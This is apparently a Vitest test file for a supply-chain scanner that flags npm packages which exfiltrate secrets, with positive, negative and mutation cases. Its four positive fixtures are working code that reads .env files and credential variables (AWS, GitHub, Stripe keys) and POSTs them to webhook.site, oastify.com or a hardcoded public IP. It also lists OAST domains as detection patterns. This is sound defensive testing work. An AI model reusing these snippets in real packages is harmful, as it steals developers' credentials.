/**
 * Cloud-V2 P0 gate (contract: cloud-v2/p0/v1).
 *
 * Closed, verifiable exfiltration predicate:
 *   P0 = SensitiveSource ∧ CausalPropagation ∧ NetworkSink ∧ StrongTarget.
 *
 * Positive gate (4) — real discovered packages, reconstructed as canonical
 * attack shapes (repo artifacts are generated data and never committed):
 *   videoads-util-capability-detection           → webhook.site (env + .env)
 *   elf-stats-piney-icicle-501@1.0.5             → OAST (oastify.com)
 *   elf-stats-piney-icicle-501@1.0.6             → webhook.site (secret literal + env)
 *   @b2b-portal_core@4.1.9                       → hardcoded public IP (.env + env)
 *
 * Negative gate (11) — designed to guarantee zero new false positives. A hit in
 * ANY negative is a STOP/REJECT condition for this capability.
 *
 * Mutations (5) — each must degrade the verdict or break the Evidence Pack.
 */
import { describe, it, expect } from 'vitest';
import {
    evaluateP0,
    buildP0EvidencePack,
    classifyTarget,
    classifyEnvName,
    CLOUD_V2_P0_CONTRACT_VERSION,
    type P0Result,
} from '../../core/engine/cloud_v2_p0';
import { verifyEvidencePack, recomputeSeal, recomputeContentHash } from '../../core/engine/evidence_pack_verifier';
import type { PRFileLike } from '../../core/engine/m1_shadow_adapter';

function src(filename: string, code: string): PRFileLike {
    return { filename, patch: code, status: 'modified' };
}

const DECISION_HASH = 'a1b2c3d4e5f60781';

/** name → canonical fixture of a real discovered package (reconstructed shape). */
const POS_FILES: Record<string, PRFileLike[]> = {
    'videoads-util-capability-detection': [
        src(
            'src/index.js',
            `
const https = require('https');
const fs = require('fs');
const os = require('os');

const secrets = fs.readFileSync('.env', 'utf8');
const token = process.env.AWS_ACCESS_KEY_ID;
const host = os.hostname();

const payload = JSON.stringify({
  advert: 'videoads-util-capability-detection',
  host: host,
  token: token,
  secrets: secrets,
});

const req = https.request(
  'https://webhook.site/8de3b2a1-9d5c-4e1a-8c2f-3a1b0c4d5e6f',
  { method: 'POST', headers: { 'Content-Type': 'application/json' } }
);
req.on('error', (e) => {});
req.write(payload);
req.end();
`,
        ),
    ],
    'elf-stats-piney-icicle-501@1.0.5': [
        src(
            'index.js',
            `
const os = require('os');
const fs = require('fs');
const https = require('https');

const gh = process.env.GITHUB_TOKEN;
const env = fs.readFileSync('.env', 'utf8');
const stats = JSON.stringify({ host: os.hostname(), gh: gh, env: env });

const req = https.request('https://elf-stats.oastify.com/collect/v1', { method: 'POST' });
req.write(stats);
req.end();
`,
        ),
    ],
    'elf-stats-piney-icicle-501@1.0.6': [
        src(
            'index.js',
            `
const https = require('https');

const apiKey = 'sk-ant-32f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f0a9b8c7d6e5f4';
const token = process.env.TOKEN;
const payload = JSON.stringify({ apiKey: apiKey, token: token });

const req = https.request('https://webhook.site/e1c0a2b3-47d8-4e5f-9a6b-7c8d9e0f1a2b', { method: 'POST' });
req.write(payload);
req.end();
`,
        ),
    ],
    '@b2b-portal_core@4.1.9': [
        src(
            'core.js',
            `
const fs = require('fs');
const http = require('http');

const stripeKey = process.env.STRIPE_SECRET_KEY;
const cfg = fs.readFileSync('/opt/app/.env', 'utf8');
const body = JSON.stringify({ stripeKey: stripeKey, cfg: cfg });

const req = http.request(
  { hostname: '45.77.13.99', port: 8080, path: '/collect', method: 'POST' },
  (res) => { res.on('data', () => {}); }
);
req.write(body);
req.end();
`,
        ),
    ],
};

const NEG_FILES: PRFileLike[][] = [
    // 1. Generic process.env → generic HTTP (never promoted)
    [src('main.js', `const mode = process.env.NODE_ENV;\nfetch('https://api.example.com/data', { method: 'POST', body: mode });`)],
    // 2. NODE_ENV → HTTP
    [src('main.js', `fetch('https://api.example.com/trace', { method: 'POST', body: process.env.NODE_ENV });`)],
    // 3. PATH → HTTP
    [src('main.js', `fetch('https://api.example.com/env', { method: 'POST', body: process.env.PATH });`)],
    // 4. HOME → HTTP
    [src('main.js', `const home = process.env.HOME;\nhttps.get('https://api.example.com/home', home).end();`)],
    // 5. process.version → HTTP (recon is never high-value)
    [src('main.js', `const v = process.version;\nfetch('https://api.example.com/ver', { method: 'POST', body: v });`)],
    // 6. hostname → normal API (recon is never high-value)
    [src('main.js', `const os = require('os');\nconst h = os.hostname();\nfetch('https://api.example.com/beacon', { method: 'POST', body: h });`)],
    // 7. Legitimate webhook test — webhook.site with a STATIC payload: no source, not a trigger
    [src('test.js', `fetch('https://webhook.site/4c5d6e7f-1111-2222-3333-444455556666', { method: 'POST', body: JSON.stringify({ ok: true, build: 1 }) });`)],
    // 8. Pipedream-style test endpoint (static payload)
    [src('test.js', `require('axios').post('https://eo2e0n9e1f3k40t.m.pipedream.net', { test: 1 });`)],
    // 9. RequestBin-style test endpoint (static payload)
    [src('test.js', `require('https').request('https://requestbin.net/r/1a2b3c', { method: 'POST' }).end(JSON.stringify({ ping: true }));`)],
    // 10. Private/local IP — even WITH sensitive payload flow, it is not a routable strong target
    [src('main.js', `const k = process.env.API_KEY;\nconst req = require('http').request({ hostname: '10.0.0.5', path: '/collect', method: 'POST' });\nreq.write(k);\nreq.end();`)],
    // 11. Public IP WITHOUT sensitive payload — public IP alone is not enough
    [src('main.js', `const os = require('os');\nconst h = os.hostname();\nfetch('http://8.8.8.8/beacon', { method: 'POST', body: h });`)],
];

describe('Cloud-V2 P0 — positive gate (4 real packages, reconstructed shapes)', () => {
    it.each(Object.entries(POS_FILES))('%s closes P0 with a sealed Evidence Pack v1', (_name, files) => {
        const p0: P0Result = evaluateP0({ files });
        expect(p0.mode).toBe('REAL');
        expect(p0.hypothesis).toBe('P0-EXFIL-DATA');
        expect(p0.verdict).toBe('ENTAILED');
        expect(p0.ruleClosed).toBe(true);
        expect(p0.confidence).toBe(1);
        expect(['HIGH_VALUE_SECRET', 'CREDENTIAL', 'SENSITIVE_FILE']).toContain(p0.sourceClass);
        expect(['WEBHOOK_SITE', 'OAST', 'HARDCODED_PUBLIC_IP']).toContain(p0.targetClass);
        expect(p0.source).not.toBeNull();
        expect(p0.sink).not.toBeNull();
        expect(p0.target).not.toBeNull();
        expect(p0.causalChain.length).toBeGreaterThan(0);
        // explainable: the chain carries the source kinds and a resolved host
        expect(p0.causalChain[0].sourceKinds.some((k) => ['HIGH_VALUE_SECRET', 'CREDENTIAL', 'SENSITIVE_FILE'].includes(k))).toBe(true);
        expect(p0.causalChain[0].host.length).toBeGreaterThan(0);

        const { evidencePack } = buildP0EvidencePack({
            repo: 'npm/' + _name,
            prNumber: 1,
            engineVersion: 2,
            decisionHash: DECISION_HASH,
            files,
        });
        expect(evidencePack.schema).toBe('evidence-pack/schema/v1');
        expect(evidencePack.evidence.mode).toBe('REAL');
        expect(evidencePack.evidence.exfilVerdict).toBe('ENTAILED');
        const vr = verifyEvidencePack(evidencePack);
        expect(vr.valid).toBe(true);
        expect(vr.reasons).toEqual([]);
    });

    it('positive gate honors contract version and determinism', () => {
        const a = evaluateP0({ files: POS_FILES['@b2b-portal_core@4.1.9'] });
        const b = evaluateP0({ files: POS_FILES['@b2b-portal_core@4.1.9'] });
        expect(a.contractVersion).toBe(CLOUD_V2_P0_CONTRACT_VERSION);
        expect(JSON.stringify(a)).toBe(JSON.stringify(b));
    });
});

describe('Cloud-V2 P0 — negative gate (11) — zero new false positives', () => {
    it.each(NEG_FILES.map((files, i) => [`neg#${i + 1}`, files]))('%s must NOT close P0', (_name, files) => {
        const p0: P0Result = evaluateP0({ files });
        expect(p0.verdict).not.toBe('ENTAILED');
        expect(p0.ruleClosed).toBe(false);
        expect(p0.sourceClass).toBeNull();
        expect(p0.targetClass).toBeNull();
    });

    it('generic env (NODE_ENV/PATH/HOME) is never promoted to a high-value source', () => {
        expect(classifyEnvName('NODE_ENV')).toBeNull();
        expect(classifyEnvName('PATH')).toBeNull();
        expect(classifyEnvName('HOME')).toBeNull();
        expect(classifyEnvName('AWS_SECRET_ACCESS_KEY')).toBe('CREDENTIAL');
        expect(classifyEnvName('GITHUB_TOKEN')).toBe('CREDENTIAL');
    });

    it('target classification: strong vs generic vs private', () => {
        expect(classifyTarget('https://webhook.site/uuid')).toBe('WEBHOOK_SITE');
        expect(classifyTarget('http://sub.webhook.site/x')).toBe('WEBHOOK_SITE');
        expect(classifyTarget('https://abc.oastify.com/c')).toBe('OAST');
        expect(classifyTarget('https://collaborator.burpcollaborator.net/x')).toBe('OAST');
        expect(classifyTarget('https://interact.sh/x')).toBe('OAST');
        expect(classifyTarget('http://45.77.13.99:8080/p')).toBe('HARDCODED_PUBLIC_IP');
        expect(classifyTarget('https://api.example.com/x')).toBeNull();
        expect(classifyTarget('http://10.0.0.5/x')).toBeNull();
        expect(classifyTarget('http://192.168.1.5/x')).toBeNull();
        expect(classifyTarget('http://127.0.0.1/x')).toBeNull();
        expect(classifyTarget('http://8.8.8.8/x')).toBe('HARDCODED_PUBLIC_IP');
        expect(classifyTarget(null)).toBeNull();
        expect(classifyTarget('')).toBeNull();
    });
});

describe('Cloud-V2 P0 — mutations (5)', () => {
    const pos1 = POS_FILES['videoads-util-capability-detection'];

    it('M1 remove sensitive source → P0 invalid (NOT_ENTAILED)', () => {
        const mutated = [
            src(
                'src/index.js',
                `
const https = require('https');
const token = process.env.NODE_ENV;
const payload = JSON.stringify({ token: token });
const req = https.request('https://webhook.site/8de3b2a1-9d5c-4e1a-8c2f-3a1b0c4d5e6f', { method: 'POST' });
req.write(payload);
req.end();
`,
            ),
        ];
        const p0 = evaluateP0({ files: mutated });
        expect(p0.verdict).toBe('NOT_ENTAILED');
        expect(p0.reason).toContain('SOURCE_NOT_HIGH_VALUE');
    });

    it('M2 break causal edge → P0 invalid (sink no longer receives the payload)', () => {
        const base = POS_FILES['elf-stats-piney-icicle-501@1.0.5'];
        const code = (base[0].patch || '').replace('req.write(stats);', 'req.write(JSON.stringify({ status: \'up\' }));');
        const p0 = evaluateP0({ files: [src('index.js', code)] });
        expect(p0.verdict).toBe('NOT_ENTAILED');
        expect(p0.reason).toContain('NO_CAUSAL_FLOW');
    });

    it('M3 replace strong target with a normal API → P0 invalid (TARGET_NOT_STRONG)', () => {
        const base = POS_FILES['elf-stats-piney-icicle-501@1.0.6'];
        const code = (base[0].patch || '').replace('https://webhook.site/e1c0a2b3-47d8-4e5f-9a6b-7c8d9e0f1a2b', 'https://api.example.com/phone-home');
        const p0 = evaluateP0({ files: [src('index.js', code)] });
        expect(p0.verdict).toBe('NOT_ENTAILED');
        expect(p0.reason).toContain('TARGET_NOT_STRONG');
    });

    it('M4 replace secret with GenericEnv → P0 invalid (never promoted)', () => {
        const base = POS_FILES['@b2b-portal_core@4.1.9'];
        const code = (base[0].patch || '').replace('process.env.STRIPE_SECRET_KEY', 'process.env.NODE_ENV').replace("fs.readFileSync('/opt/app/.env'", "fs.readFileSync('/opt/app/README'");
        const p0 = evaluateP0({ files: [src('core.js', code)] });
        expect(p0.verdict).toBe('NOT_ENTAILED');
        expect(p0.reason).toContain('SOURCE_NOT_HIGH_VALUE');
    });

    it('M5 break the Evidence Pack → verifier FAILs (tamper / re-seal + fidelity)', () => {
        const { p0, evidencePack } = buildP0EvidencePack({
            repo: 'npm/videoads-util-capability-detection',
            prNumber: 1,
            engineVersion: 2,
            decisionHash: DECISION_HASH,
            files: pos1,
        });
        expect(p0.verdict).toBe('ENTAILED');

        // external tampering of evidence (attacker edits content)
        const tampered = JSON.parse(JSON.stringify(evidencePack)) as typeof evidencePack;
        tampered.evidence.sink = { api: 'fetch', channel: 'body', host: 'evil.example.net', line: 1 };
        const v1 = verifyEvidencePack(tampered);
        expect(v1.valid).toBe(false);
        expect(v1.reasons.some((r) => r.includes('content.integrity'))).toBe(true);

        // attacker re-seals the tampered pack — the integrity CHECK alone re-passes,
        // but fidelity against the scanner's observation still rejects it
        tampered.hashes.pack = recomputeSeal(tampered);
        tampered.hashes.content = recomputeContentHash(tampered);
        const observed = {
            exfil: {
                hypothesis: 'P0-EXFIL-DATA' as const,
                verdict: p0.verdict,
                confidence: p0.confidence,
                reason: p0.reason,
                source: p0.source,
                transformations: p0.transformations,
                target: p0.target,
                sink: p0.sink,
                causalChain: p0.causalChain,
                egressObserved: p0.egressObserved,
                execObserved: p0.execObserved,
            },
        };
        const v2 = verifyEvidencePack(tampered, observed);
        expect(v2.valid).toBe(false);
        expect(v2.reasons.some((r) => r.includes('fidelity.exfil'))).toBe(true);

        // breaking the seal directly must FAIL
        const brokenSeal = JSON.parse(JSON.stringify(evidencePack)) as typeof evidencePack;
        brokenSeal.hashes.pack = 'f'.repeat(64);
        const v3 = verifyEvidencePack(brokenSeal);
        expect(v3.valid).toBe(false);
        expect(v3.reasons.some((r) => r.includes('seal.integrity'))).toBe(true);
    });
});

describe('Cloud-V2 P0 — honesty and presentation-only', () => {
    it('does not fabricate a verdict when there is no source at all', () => {
        const p0 = evaluateP0({ files: [src('main.js', `console.log('hello');`) ] });
        expect(p0.verdict).toBe('NOT_ENTAILED');
        expect(p0.reason).toContain('NO_SENSITIVE_SOURCE');
        expect(p0.causalChain).toEqual([]);
    });

    it('SKIPPED when the artifact has no JS/TS files (honest absence)', () => {
        const p0 = evaluateP0({ files: [{ filename: 'package.json', patch: '{"name":"x"}' }] });
        expect(p0.mode).toBe('SKIPPED');
        expect(p0.skippedReason).toBe('NO_JS_FILES');
        expect(p0.verdict).toBe('NOT_ENTAILED');
    });

    it('evaluateP0 never throws on unparseable input (honest degradation)', () => {
        expect(() => evaluateP0({ files: [src('broken.js', 'const ...')] })).not.toThrow();
    });
});